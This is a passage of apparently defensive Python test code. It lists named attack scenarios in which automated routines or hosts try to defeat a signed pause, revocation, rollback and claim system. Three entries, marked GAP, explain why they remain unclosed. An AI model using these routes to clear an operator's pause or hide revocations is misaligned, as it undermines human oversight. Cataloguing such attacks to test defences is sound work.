    Attack(36, "the-host-hides-a-revocation-this-machine-saw", the_host_hides_a_revocation_this_machine_saw, sync.TIP_WENT_BACK, SYNC),
    Attack(36, "the-host-hides-a-revocation-from-a-machine-that-never-saw-it", the_host_hides_a_revocation_from_a_machine_that_never_saw_it, GAP, SYNC,
           "A machine that never saw the revocation has nothing local to compare with: the older history verifies. What narrows it: the machine "
           "refuses to go back once any fetch has shown it the newer tip, and a second host or a signed checkpoint (gates doc, measure 2) would "
           "show the difference. Open."),
    Attack(36, "the-work-host-goes-back-to-before-the-pause", the_work_host_goes_back_to_before_the_pause, workstore.TIP_WENT_BACK, WORK_READER),
    Attack(36, "the-work-host-goes-back-to-before-a-live-claim", the_work_host_goes_back_to_before_a_live_claim, workstore.TIP_WENT_BACK, WORK_READER),
    Attack(36, "the-work-host-goes-back-for-a-machine-that-never-saw-the-pause", the_work_host_goes_back_for_a_machine_that_never_saw_the_pause, GAP,
           WORK_READER,
           "As with the revocation above: a machine that never saw the pause has nothing local to compare with, and the shorter history folds. "
           "Only a host that refuses a force-push, or a second place that holds the tip, closes it."),
    Attack(37, "a-routine-writes-a-confirmation", a_routine_writes_a_confirmation, codes.COMMIT_NOT_SIGNED_BY_THE_STATE_WRITER, STATE_HOOK),
    Attack(37, "a-routine-moves-the-active-pointer", a_routine_moves_the_active_pointer, codes.COMMIT_NOT_SIGNED_BY_THE_STATE_WRITER, STATE_HOOK),
    Attack(37, "a-routine-writes-a-rollback", a_routine_writes_a_rollback, codes.COMMIT_NOT_SIGNED_BY_THE_STATE_WRITER, STATE_HOOK),
    Attack(37, "a-routine-writes-a-pull-approval", a_routine_writes_a_pull_approval, work.MALFORMED, WORK_HOOK),
    Attack(37, "a-routine-clears-the-pause", a_routine_clears_the_pause, work.OUTSIDE_SCOPE, WORK_HOOK),
    Attack(37, "a-process-with-a-writer-key-clears-the-pause", a_process_with_a_writer_key_clears_the_pause, work.PAUSE_NOT_SIGNED, WORK_HOOK),
    Attack(37, "a-routine-writes-a-work-item", a_routine_writes_a_work_item, work.OUTSIDE_SCOPE, WORK_HOOK),
    Attack(37, "a-routine-triggered-by-its-own-commit", a_routine_triggered_by_its_own_commit, routines.UNCHANGED, ROUTINE),
    Attack(37, "a-routine-force-pushes-over-the-pause", a_routine_force_pushes_over_the_pause, workstore.HISTORY_REWRITTEN, WORK_READER),
    Attack(37, "a-routine-note-dated-ahead-frees-a-live-claim", a_routine_note_dated_ahead_frees_a_live_claim, work.TIME_AHEAD, WORK_READER),
    Attack(37, "a-routine-note-dated-ahead-then-an-honest-commit", a_routine_note_dated_ahead_then_an_honest_commit, work.TIME_AHEAD, WORK_READER),
    Attack(37, "a-routine-note-dated-back-stops-every-reader", a_routine_note_dated_back_stops_every_reader, work.TIME, WORK_READER),
    Attack(37, "a-push-with-the-routine-key-that-no-reader-can-fold", a_push_with_the_routine_key_that_no_reader_can_fold, GAP, WORK_READER,
           "On a host without hooks, push access is enough to put a commit on the branch that no reader accepts (unsigned, or a history that "
           "leaves the one readers hold). Readers keep what they had, so nothing false is believed, but no factory can read or write the work "
           "state until the branch is put back. Readers can hold what is true; only the host can keep the branch writable."),
    Attack(38, "a-self-test-starts-while-a-task-runs", a_self_test_starts_while_a_task_runs, st.NO_SUCH_TRANSITION, RULES),
    Attack(38, "a-task-is-dispatched-during-a-self-test", a_task_is_dispatched_during_a_self_test, st.RULES[1][0], RULES),
    Attack(38, "a-decoy-in-a-normal-tasks-workspace", a_decoy_in_a_normal_tasks_workspace, sched.SELF_TEST_FILE, SCHEDULER),
    Attack(39, "a-rollback-from-a-regression-signal-a-cell-wrote", a_rollback_from_a_regression_signal_a_cell_wrote, ONLY_THE_OPERATOR, SCHEDULER),
    Attack(39, "a-rollback-two-steps-back", a_rollback_two_steps_back, sync.NO_TARGET, SYNC),
    Attack(39, "a-rollback-to-a-revoked-release", a_rollback_to_a_revoked_release, sync.TARGET_REVOKED, SYNC),
    Attack(40, "two-operators-claim-the-same-task-at-once", two_operators_claim_the_same_task_at_once, NOT_A_FAST_FORWARD, HOST),
    Attack(40, "a-second-claim-on-a-task-somebody-holds", a_second_claim_on_a_task_somebody_holds, work.ALREADY_CLAIMED, WORK_HOOK),
    Attack(40, "a-claim-taken-from-a-live-holder", a_claim_taken_from_a_live_holder, work.CLAIM_NOT_EXPIRED, WORK_HOOK),
    Attack(40, "a-claim-that-outlives-its-silent-holder", a_claim_that_outlives_its_silent_holder, ev.KIND_CLAIM_EXPIRED, SCHEDULER),
    Attack(41, "a-request-for-two-notified-to-one", a_request_for_two_notified_to_one, INBOX_COMPLETED, READER),
    Attack(41, "the-second-operator-signs-on-a-stale-checkout", the_second_operator_signs_on_a_stale_checkout, sync.CHECKOUT_BEHIND, COMMAND),
)
